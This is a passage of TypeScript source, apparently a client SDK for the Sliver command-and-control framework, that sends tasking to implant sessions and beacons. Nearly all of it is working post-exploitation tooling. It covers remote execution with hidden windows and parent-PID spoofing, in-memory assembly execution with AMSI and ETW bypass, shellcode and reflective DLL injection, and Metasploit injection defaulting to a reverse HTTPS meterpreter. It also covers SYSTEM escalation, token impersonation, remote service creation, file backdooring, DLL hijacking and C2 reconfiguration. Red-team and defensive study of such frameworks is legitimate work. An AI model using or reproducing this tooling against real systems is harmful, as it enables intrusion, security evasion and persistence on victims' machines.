        { Hive: hive, Path: path, Key: key, Hostname: "", Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  // --- Explicit M4 execution and privilege APIs ---

  private executeTarget(request: CommonRequest, options: ExecuteOptions, timeoutSeconds: OperationTimeout) {
    assertNonEmptyString(options.path, "Executable path");
    const args = m4StringArray(options.args);
    const background = options.background ?? false;
    const output = !background && (options.output ?? true);
    const stdout = options.stdoutPath ?? "";
    const stderr = options.stderrPath ?? "";
    const parentPid = boundedUint32(options.parentPid ?? 0, "Parent process id");
    const useToken = options.useToken ?? false;
    const hideWindow = options.hideWindow ?? false;
    const windowsRequest = useToken || hideWindow || parentPid !== 0;

    if (windowsRequest) {
      if (options.envInheritance || Object.keys(options.env ?? {}).length > 0) {
        throw new Error("Environment options cannot be combined with Windows execution modifiers");
      }
      const rpc = !request.Async && output ? this.workbenchArtifactRpc : this.rpc;
      return withTimeoutSignal(timeoutSeconds, (signal) =>
        rpc.executeWindows(
          {
            Path: options.path,
            Args: args,
            Output: output,
            Stdout: stdout,
            Stderr: stderr,
            UseToken: useToken,
            HideWindow: hideWindow,
            Background: background,
            PPid: parentPid,
            Request: request,
          },
          { signal },
        ),
      );
    }

    const env = m4Environment(options.env);
    const rpc = !request.Async && output ? this.workbenchArtifactRpc : this.rpc;
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      rpc.execute(
        {
          Path: options.path,
          Args: args,
          Output: output,
          Stdout: stdout,
          Stderr: stderr,
          EnvInheritance: options.envInheritance ?? false,
          Env: env,
          Background: background,
          PPid: 0,
          Request: request,
        },
        { signal },
      ),
    );
  }

  executeSession(
    sessionId: string,
    options: ExecuteOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.executeTarget(this.m4SessionRequest(sessionId, timeoutSeconds), options, timeoutSeconds);
  }

  executeBeacon(
    beaconId: string,
    options: ExecuteOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.executeTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), options, timeoutSeconds);
  }

  executeChildrenSession(sessionId: string, timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.executeChildren(
        { Request: this.m4SessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  executeChildrenBeacon(beaconId: string, timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.executeChildren(
        { Request: this.m4BeaconRequest(beaconId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  private executeAssemblyTarget(
    request: CommonRequest,
    assembly: Buffer,
    options: ExecuteAssemblyOptions,
    timeoutSeconds: OperationTimeout,
  ) {
    const isDll = options.isDll ?? false;
    if (isDll && (!options.className?.trim() || !options.method?.trim())) {
      throw new Error("DLL assembly execution requires a class name and method");
    }
    if (!options.inProcess && (options.runtime || options.amsiBypass || options.etwBypass)) {
      throw new Error("Runtime, AMSI bypass, and ETW bypass require in-process assembly execution");
    }

    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const ownedAssembly = m4ArtifactCopy(assembly, "Assembly");
      try {
        return await this.artifactRpc.executeAssembly(
          {
            Assembly: ownedAssembly,
            Arguments: m4StringArray(options.arguments),
            Process: options.process ?? "notepad.exe",
            IsDLL: isDll,
            Arch: options.arch ?? "x84",
            ClassName: options.className ?? "",
            Method: options.method ?? "",
            AppDomain: options.appDomain ?? "",
            PPid: boundedUint32(options.parentPid ?? 0, "Parent process id"),
            ProcessArgs: options.processArgs === undefined ? [""] : m4StringArray(options.processArgs),
            InProcess: options.inProcess ?? false,
            Runtime: options.runtime ?? "",
            AmsiBypass: options.amsiBypass ?? false,
            EtwBypass: options.etwBypass ?? false,
            Request: request,
          },
          { signal },
        );
      } finally {
        ownedAssembly.fill(0);
      }
    });
  }

  executeAssemblySession(
    sessionId: string,
    assembly: Buffer,
    options: ExecuteAssemblyOptions = {},
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.executeAssemblyTarget(
      this.m4SessionRequest(sessionId, timeoutSeconds),
      assembly,
      options,
      timeoutSeconds,
    );
  }

  executeAssemblyBeacon(
    beaconId: string,
    assembly: Buffer,
    options: ExecuteAssemblyOptions = {},
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.executeAssemblyTarget(
      this.m4BeaconRequest(beaconId, timeoutSeconds),
      assembly,
      options,
      timeoutSeconds,
    );
  }

  private executeShellcodeTarget(
    request: CommonRequest,
    shellcode: Buffer,
    options: ExecuteShellcodeOptions,
    timeoutSeconds: OperationTimeout,
  ) {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const ownedShellcode = m4ArtifactCopy(shellcode, "Shellcode");
      try {
        return await this.artifactRpc.task(
          {
            Encoder: "",
            RWXPages: options.rwxPages ?? false,
            Pid: boundedUint32(options.pid ?? 0, "Shellcode process id"),
            Data: ownedShellcode,
            Request: request,
          },
          { signal },
        );
      } finally {
        ownedShellcode.fill(0);
      }
    });
  }

  executeShellcodeSession(
    sessionId: string,
    shellcode: Buffer,
    options: ExecuteShellcodeOptions = {},
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.executeShellcodeTarget(
      this.m4SessionRequest(sessionId, timeoutSeconds),
      shellcode,
      options,
      timeoutSeconds,
    );
  }

  executeShellcodeBeacon(
    beaconId: string,
    shellcode: Buffer,
    options: ExecuteShellcodeOptions = {},
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.executeShellcodeTarget(
      this.m4BeaconRequest(beaconId, timeoutSeconds),
      shellcode,
      options,
      timeoutSeconds,
    );
  }

  private sideloadTarget(
    request: CommonRequest,
    data: Buffer,
    options: SideloadOptions,
    timeoutSeconds: OperationTimeout,
  ) {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const ownedData = m4ArtifactCopy(data, "Sideload library");
      try {
        return await this.artifactRpc.sideload(
          {
            Data: ownedData,
            ProcessName: options.processName ?? "c:\\windows\\system32\\notepad.exe",
            Args: m4StringArray(options.args),
            EntryPoint: options.entryPoint ?? "",
            Kill: !(options.keepAlive ?? false),
            isDLL: options.isDll ?? false,
            isUnicode: options.isUnicode ?? false,
            PPid: boundedUint32(options.parentPid ?? 0, "Parent process id"),
            ProcessArgs: options.processArgs === undefined ? [""] : m4StringArray(options.processArgs),
            Request: request,
          },
          { signal },
        );
      } finally {
        ownedData.fill(0);
      }
    });
  }

  sideloadSession(
    sessionId: string,
    data: Buffer,
    options: SideloadOptions = {},
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.sideloadTarget(this.m4SessionRequest(sessionId, timeoutSeconds), data, options, timeoutSeconds);
  }

  sideloadBeacon(
    beaconId: string,
    data: Buffer,
    options: SideloadOptions = {},
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.sideloadTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), data, options, timeoutSeconds);
  }

  private spawnDllTarget(
    request: CommonRequest,
    data: Buffer,
    options: SpawnDllOptions,
    timeoutSeconds: OperationTimeout,
  ) {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const ownedData = m4ArtifactCopy(data, "Reflective DLL");
      try {
        return await this.artifactRpc.spawnDll(
          {
            Data: ownedData,
            ProcessName: options.processName ?? "c:\\windows\\system32\\notepad.exe",
            Args: m4StringArray(options.args),
            EntryPoint: options.entryPoint ?? "ReflectiveLoader",
            Kill: !(options.keepAlive ?? false),
            PPid: 0,
            ProcessArgs: [],
            Request: request,
          },
          { signal },
        );
      } finally {
        ownedData.fill(0);
      }
    });
  }

  spawnDllSession(
    sessionId: string,
    data: Buffer,
    options: SpawnDllOptions = {},
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.spawnDllTarget(this.m4SessionRequest(sessionId, timeoutSeconds), data, options, timeoutSeconds);
  }

  spawnDllBeacon(
    beaconId: string,
    data: Buffer,
    options: SpawnDllOptions = {},
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.spawnDllTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), data, options, timeoutSeconds);
  }

  getShellcodeEncoderMap(timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.shellcodeEncoderMap({}, { signal }));
  }

  private migrateTarget(request: CommonRequest, options: MigrateOptions, timeoutSeconds: OperationTimeout) {
    const pid = boundedUint32(options.pid ?? 0, "Migration process id");
    const processName = options.processName?.trim() ?? "";
    if (pid === 0 && processName === "") {
      throw new Error("Migration requires either a process id or process name");
    }
    const config = m4ImplantConfig(options.config);
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      try {
        return await this.rpc.migrate(
          {
            Pid: pid,
            Config: config.value,
            Encoder: options.encoder ?? ShellcodeEncoder.NONE,
            Name: options.name,
            ProcName: processName,
            Request: request,
          },
          { signal },
        );
      } finally {
        config.dispose();
      }
    }).finally(config.dispose);
  }

  migrateSession(
    sessionId: string,
    options: MigrateOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.migrateTarget(this.m4SessionRequest(sessionId, timeoutSeconds), options, timeoutSeconds);
  }

  migrateBeacon(
    beaconId: string,
    options: MigrateOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.migrateTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), options, timeoutSeconds);
  }

  private msfTarget(request: CommonRequest, options: MsfOptions, timeoutSeconds: OperationTimeout) {
    assertNonEmptyString(options.lhost, "Metasploit listen host");
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.msf(
        {
          Payload: options.payload ?? "meterpreter_reverse_https",
          LHost: options.lhost,
          LPort: boundedPort(options.lport ?? 4444, "Metasploit listen port"),
          Encoder: options.encoder ?? "",
          Iterations: boundedInt32(options.iterations ?? 1, "Metasploit encoder iterations"),
          Request: request,
        },
        { signal },
      ),
    );
  }

  msfSession(sessionId: string, options: MsfOptions, timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.msfTarget(this.m4SessionRequest(sessionId, timeoutSeconds), options, timeoutSeconds);
  }

  msfBeacon(beaconId: string, options: MsfOptions, timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.msfTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), options, timeoutSeconds);
  }

  private msfRemoteTarget(request: CommonRequest, options: MsfRemoteOptions, timeoutSeconds: OperationTimeout) {
    assertNonEmptyString(options.lhost, "Metasploit listen host");
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.msfRemote(
        {
          Payload: options.payload ?? "meterpreter_reverse_https",
          LHost: options.lhost,
          LPort: boundedPort(options.lport ?? 4444, "Metasploit listen port"),
          Encoder: options.encoder ?? "",
          Iterations: boundedInt32(options.iterations ?? 1, "Metasploit encoder iterations"),
          PID: boundedUint32(options.pid, "Metasploit injection process id"),
          Request: request,
        },
        { signal },
      ),
    );
  }

  msfRemoteSession(
    sessionId: string,
    options: MsfRemoteOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.msfRemoteTarget(this.m4SessionRequest(sessionId, timeoutSeconds), options, timeoutSeconds);
  }

  msfRemoteBeacon(
    beaconId: string,
    options: MsfRemoteOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.msfRemoteTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), options, timeoutSeconds);
  }

  runSshSession(
    sessionId: string,
    options: SshCommandOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    assertNonEmptyString(options.username, "SSH username");
    assertNonEmptyString(options.hostname, "SSH hostname");
    if (options.kerberosRealm && !options.kerberosKeytab) {
      throw new Error("A Kerberos realm requires a keytab");
    }

    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      let ownedPrivateKey: Buffer = Buffer.alloc(0);
      let ownedKeytab: Buffer = Buffer.alloc(0);
      try {
        ownedPrivateKey = m4SecretCopy(options.privateKey, "SSH private key");
        ownedKeytab = m4SecretCopy(options.kerberosKeytab, "Kerberos keytab");
        return await this.workbenchArtifactRpc.runSSHCommand(
          {
            Username: options.username,
            Hostname: options.hostname,
            Port: boundedPort(options.port ?? 22, "SSH port"),
            Command: Array.isArray(options.command) ? options.command.join(" ") : (options.command ?? ""),
            Password: options.password ?? "",
            PrivKey: ownedPrivateKey,
            Krb5Conf: options.kerberosConfigPath ?? "/etc/krb5.conf",
            Keytab: ownedKeytab,
            Realm: options.kerberosRealm ?? "",
            Request: this.m4SessionRequest(sessionId, timeoutSeconds),
          },
          { signal },
        );
      } finally {
        ownedPrivateKey.fill(0);
        ownedKeytab.fill(0);
      }
    });
  }

  startRemoteServiceSession(
    sessionId: string,
    options: StartRemoteServiceOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    assertBoundedNonEmptyString(
      options.hostname,
      "Remote service hostname",
      M4_REMOTE_HOSTNAME_MAX_CHARACTERS,
    );
    assertBoundedNonEmptyString(
      options.serviceName,
      "Remote service name",
      M4_REMOTE_SERVICE_NAME_MAX_CHARACTERS,
    );
    assertBoundedNonEmptyString(
      options.serviceDescription,
      "Remote service description",
      M4_REMOTE_SERVICE_DESCRIPTION_MAX_CHARACTERS,
    );
    assertBoundedNonEmptyString(
      options.binaryPath,
      "Remote service binary path",
      M4_REMOTE_COMMAND_LINE_MAX_CHARACTERS,
    );
    assertBoundedString(
      options.args ?? "",
      "Remote service arguments",
      M4_REMOTE_COMMAND_LINE_MAX_CHARACTERS,
    );

    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.startService(
        {
          ServiceName: options.serviceName,
          ServiceDescription: options.serviceDescription,
          BinPath: options.binaryPath,
          Hostname: options.hostname,
          Arguments: options.args ?? "",
          Request: this.m4SessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  removeRemoteServiceSession(
    sessionId: string,
    options: RemoveRemoteServiceOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    assertBoundedNonEmptyString(
      options.hostname,
      "Remote service hostname",
      M4_REMOTE_HOSTNAME_MAX_CHARACTERS,
    );
    assertBoundedNonEmptyString(
      options.serviceName,
      "Remote service name",
      M4_REMOTE_SERVICE_NAME_MAX_CHARACTERS,
    );

    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.removeService(
        {
          ServiceInfo: {
            Hostname: options.hostname,
            ServiceName: options.serviceName,
          },
          Request: this.m4SessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  private runAsTarget(request: CommonRequest, options: RunAsOptions, timeoutSeconds: OperationTimeout) {
    assertNonEmptyString(options.username, "Run-as username");
    assertNonEmptyString(options.processName, "Run-as process path");
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.runAs(
        {
          Username: options.username,
          ProcessName: options.processName,
          Args: options.args ?? "",
          Domain: options.domain ?? "",
          Password: options.password ?? "",
          HideWindow: !(options.showWindow ?? false),
          NetOnly: options.netOnly ?? false,
          Request: request,
        },
        { signal },
      ),
    );
  }

  runAsSession(
    sessionId: string,
    options: RunAsOptions,
    timeoutSeconds: OperationTimeout = M4_IDENTITY_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_IDENTITY_TIMEOUT_SECONDS);
    return this.runAsTarget(this.m4SessionRequest(sessionId, timeoutSeconds), options, timeoutSeconds);
  }

  runAsBeacon(
    beaconId: string,
    options: RunAsOptions,
    timeoutSeconds: OperationTimeout = M4_IDENTITY_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_IDENTITY_TIMEOUT_SECONDS);
    return this.runAsTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), options, timeoutSeconds);
  }

  private makeTokenTarget(request: CommonRequest, options: MakeTokenOptions, timeoutSeconds: OperationTimeout) {
    assertNonEmptyString(options.username, "Token username");
    assertNonEmptyString(options.password, "Token password");
    const logonType = options.logonType ?? 9;
    if (!isWindowsLogonType(logonType)) throw new Error("Unsupported Windows logon type");
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.makeToken(
        {
          Username: options.username,
          Password: options.password,
          Domain: options.domain ?? "",
          LogonType: logonType,
          Request: request,
        },
        { signal },
      ),
    );
  }

  makeTokenSession(
    sessionId: string,
    options: MakeTokenOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.makeTokenTarget(this.m4SessionRequest(sessionId, timeoutSeconds), options, timeoutSeconds);
  }

  makeTokenBeacon(
    beaconId: string,
    options: MakeTokenOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.makeTokenTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), options, timeoutSeconds);
  }

  private impersonateTarget(request: CommonRequest, username: string, timeoutSeconds: OperationTimeout) {
    assertNonEmptyString(username, "Impersonation username");
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.impersonate({ Username: username, Request: request }, { signal }),
    );
  }

  impersonateSession(
    sessionId: string,
    username: string,
    timeoutSeconds: OperationTimeout = M4_IDENTITY_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_IDENTITY_TIMEOUT_SECONDS);
    return this.impersonateTarget(this.m4SessionRequest(sessionId, timeoutSeconds), username, timeoutSeconds);
  }

  impersonateBeacon(
    beaconId: string,
    username: string,
    timeoutSeconds: OperationTimeout = M4_IDENTITY_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_IDENTITY_TIMEOUT_SECONDS);
    return this.impersonateTarget(this.m4BeaconRequest(beaconId, timeoutSeconds), username, timeoutSeconds);
  }

  revToSelfSession(sessionId: string, timeoutSeconds: OperationTimeout = M4_IDENTITY_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_IDENTITY_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.revToSelf({ Request: this.m4SessionRequest(sessionId, timeoutSeconds) }, { signal }),
    );
  }

  revToSelfBeacon(beaconId: string, timeoutSeconds: OperationTimeout = M4_IDENTITY_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_IDENTITY_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.revToSelf({ Request: this.m4BeaconRequest(beaconId, timeoutSeconds) }, { signal }),
    );
  }

  getSystemSession(
    sessionId: string,
    options: GetSystemOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    const config = m4ImplantConfig(options.config);
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      try {
        return await this.rpc.getSystem(
          {
            HostingProcess: options.hostingProcess ?? "spoolsv.exe",
            Config: config.value,
            Name: "",
            Request: this.m4SessionRequest(sessionId, timeoutSeconds),
          },
          { signal },
        );
      } finally {
        config.dispose();
      }
    }).finally(config.dispose);
  }

  getPrivsSession(sessionId: string, timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.getPrivs({ Request: this.m4SessionRequest(sessionId, timeoutSeconds) }, { signal }),
    );
  }

  getPrivsBeacon(beaconId: string, timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.getPrivs({ Request: this.m4BeaconRequest(beaconId, timeoutSeconds) }, { signal }),
    );
  }

  backdoorSession(
    sessionId: string,
    options: BackdoorOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    assertNonEmptyString(options.filePath, "Backdoor remote file path");
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.backdoor(
        {
          FilePath: options.filePath,
          ProfileName: options.profileName ?? "",
          Name: options.name ?? "",
          Request: this.m4SessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  hijackDllSession(
    sessionId: string,
    options: HijackDllOptions,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    assertNonEmptyString(options.referenceDllPath, "Reference DLL path");
    assertNonEmptyString(options.targetLocation, "DLL target location");
    if (options.targetDll && options.profileName) {
      throw new Error("DLL hijack accepts either target DLL bytes or a profile, not both");
    }

    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      let ownedReferenceDll: Buffer = Buffer.alloc(0);
      let ownedTargetDll: Buffer = Buffer.alloc(0);
      try {
        ownedReferenceDll = m4ArtifactCopy(options.referenceDll, "Reference DLL");
        ownedTargetDll = m4ArtifactCopy(options.targetDll, "Target DLL");
        return await this.artifactRpc.hijackDLL(
          {
            ReferenceDLLPath: options.referenceDllPath,
            TargetLocation: options.targetLocation,
            ReferenceDLL: ownedReferenceDll,
            TargetDLL: ownedTargetDll,
            ProfileName: options.profileName ?? "",
            Name: options.name ?? "",
            Request: this.m4SessionRequest(sessionId, timeoutSeconds),
          },
          { signal },
        );
      } finally {
        ownedReferenceDll.fill(0);
        ownedTargetDll.fill(0);
      }
    });
  }

  killSession(sessionId: string, force = false, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Empty> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.kill(
        { Force: force, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  killBeacon(beaconId: string, force = false, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Empty> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.kill(
        { Force: force, Request: this.beaconRequest(beaconId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  reconfigureBeacon(
    beaconId: string,
    options: BeaconReconfigureOptions,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ): Promise<Reconfigure> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.reconfigure(
        {
          ReconnectInterval: options.reconnectIntervalNanoseconds ?? "0",
          BeaconInterval: options.intervalNanoseconds ?? "0",
          BeaconJitter: options.jitterNanoseconds ?? "0",
          C2URI: options.c2Uri ?? "",
          Request: this.beaconRequest(beaconId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  openSessionFromBeacon(
    beaconId: string,
    c2s: string[],
    delayNanoseconds = "0",
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ): Promise<OpenSession> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.openSession(
        {
          C2s: c2s,
          Delay: delayNanoseconds,
          Request: this.beaconRequest(beaconId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  closeSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Empty> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.closeSession(
        { Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  getBeaconTasks(beaconId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<BeaconTasks> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.inventoryRpc.getBeaconTasks({ ID: beaconId }, { signal }),
    );
  }

  /**
   * Attach a typed handle to any queued beacon operation. The codec is a
   * generated protobuf message (for example sliverpb.Ping), not an RPC name.
   * Handles resolve the current channel on every fetch and survive reconnects.
   */
  beaconTask<T>(
    taskId: string,
    decoder: BeaconTaskDecoder<T>,
    options: { readonly beaconId?: string; readonly timeoutSeconds?: number } = {},
  ): BeaconTaskHandle<T> {
    return createBeaconTaskHandle({
      taskId, decoder, beaconId: options.beaconId,
      defaultTimeoutSeconds: options.timeoutSeconds,
      getRpc: () => this.rpcClients["task-content"],
      events: this.taskResult$,
      cancel: (id, operation) => this.cancelBeaconTask(id, operation),
    });
  }

  fetchBeaconTask(taskId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<BeaconTask> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.taskContentRpc.getBeaconTaskContent({ ID: taskId }, { signal }),
    );
  }

  /**
   * Register an in-memory native extension. The artifact channel is required:
   * a Rust DLL can exceed the control channel's 8 MiB send limit.
   */
  registerNativeExtensionSession(
    sessionId: string,
    extension: NativeExtensionRegistration,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ): Promise<RegisterExtension> {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.registerNativeExtension(this.sessionRequest(sessionId, timeoutSeconds), extension, timeoutSeconds);
  }

  /** Queue in-memory native extension registration for a beacon. */
  registerNativeExtensionBeacon(
    beaconId: string,
    extension: NativeExtensionRegistration,
    timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS,
  ): Promise<RegisterExtension> {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return this.registerNativeExtension(this.beaconRequest(beaconId, timeoutSeconds), extension, timeoutSeconds);
  }

  private registerNativeExtension(
    request: CommonRequest,
    extension: NativeExtensionRegistration,
    timeoutSeconds: OperationTimeout,
  ): Promise<RegisterExtension> {
    const name = checkedNativeExtensionName(extension.name);
    const init = checkedNativeExtensionInit(extension.init);
    if (extension.os !== "windows" && extension.os !== "linux" && extension.os !== "darwin") {
      throw new Error("Native extension OS is unsupported");
    }
    if (!Buffer.isBuffer(extension.data) || extension.data.length === 0 ||
      extension.data.length > NATIVE_EXTENSION_MAX_BYTES) {
      throw new Error(`Native extension must contain 1 to ${NATIVE_EXTENSION_MAX_BYTES} bytes`);
    }

    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const data = Buffer.from(extension.data);
